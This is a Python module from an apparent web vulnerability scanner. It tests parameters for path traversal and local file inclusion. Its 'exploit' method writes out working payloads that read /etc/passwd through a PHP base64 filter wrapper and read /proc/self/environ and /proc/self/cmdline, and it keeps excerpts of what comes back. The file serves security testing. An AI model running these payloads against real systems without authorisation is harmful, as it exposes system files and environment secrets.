"""Path traversal / LFI: file-ish params vs OS file indicators."""

from __future__ import annotations

from ....context import Context
from ....findings import Finding
from ..base import Baseline, Check, CheckBudget, Target, build_url, timed_get


class TraversalCheck(Check):
    id = "web-traversal"
    name = "Path traversal / LFI"
    category = "directory_traversal"
    owasp = "A01:2021"
    cwe = 22
    source_skill = "performing-directory-traversal-testing"
    payload_categories = ("directory_traversal",)
    parts = ("query", "path")

    def applicable(self, target: Target, ctx: Context) -> bool:
        if target.part not in self.parts:
            return False
        fileish = set(ctx.data.wordlist("file_params")) or {
            "file", "path", "page", "include", "template", "doc", "document",
            "folder", "download", "read", "load", "view", "img", "image"}
        return target.param.lower() in fileish or "/" in (target.example or "") or "." in (target.example or "")

    def _indicators(self, ctx: Context):
        lin = [s["indicator"] for s in ctx.data.signatures("traversal_indicators") if s.get("os") == "linux"]
        win = [s["indicator"] for s in ctx.data.signatures("traversal_indicators") if s.get("os") == "windows"]
        return (lin or ["root:x:", "root:*:", "daemon:"]), (win or ["[fonts]", "[extensions]"])

    def probe(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        base = Baseline().get(ctx, target, budget)
        lin, win = self._indicators(ctx)
        for e in self.payloads(ctx):
            if budget.exhausted:
                break
            payload = e["payload"]
            r, _ = timed_get(ctx, build_url(target, payload), budget)
            if r is None:
                continue
            hit_l = [i for i in lin if i in r.text]
            hit_w = [i for i in win if i in r.text]
            if (hit_l or hit_w) and not (base and any(i in base["sample"] for i in hit_l + hit_w)):
                return [self.finding(
                    target, name="Path traversal — OS file contents returned", severity="high",
                    confidence="firm", payload=payload,
                    evidence={"indicators": hit_l + hit_w, "os": "linux" if hit_l else "windows"},
                    remediation="Resolve the path and confirm it stays within an allowed base directory.",
                )]
        return []

    def exploit(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        """--traversal-deep: PHP wrappers and process files."""
        import base64
        deep = [
            ("php://filter/convert.base64-encode/resource=/etc/passwd", "b64:root"),
            ("/proc/self/environ", "PATH="),
            ("/proc/self/cmdline", "\x00"),
        ]
        for payload, _ in deep:
            if budget.exhausted:
                break
            r, _ = timed_get(ctx, build_url(target, payload), budget)
            if r is None:
                continue
            body = r.text
            decoded = ""
            if "filter" in payload:
                try:
                    decoded = base64.b64decode(body.strip()[:4000]).decode("latin1")
                except Exception:  # noqa: BLE001
                    decoded = ""
            if "root:x:" in body or "root:x:" in decoded or "PATH=" in body:
                return [self.finding(
                    target, name=f"Path traversal exploited via {payload.split(':')[0] or payload}",
                    severity="high", confidence="firm", payload=payload,
                    evidence={"excerpt": (decoded or body)[:300]},
                )]
        return []
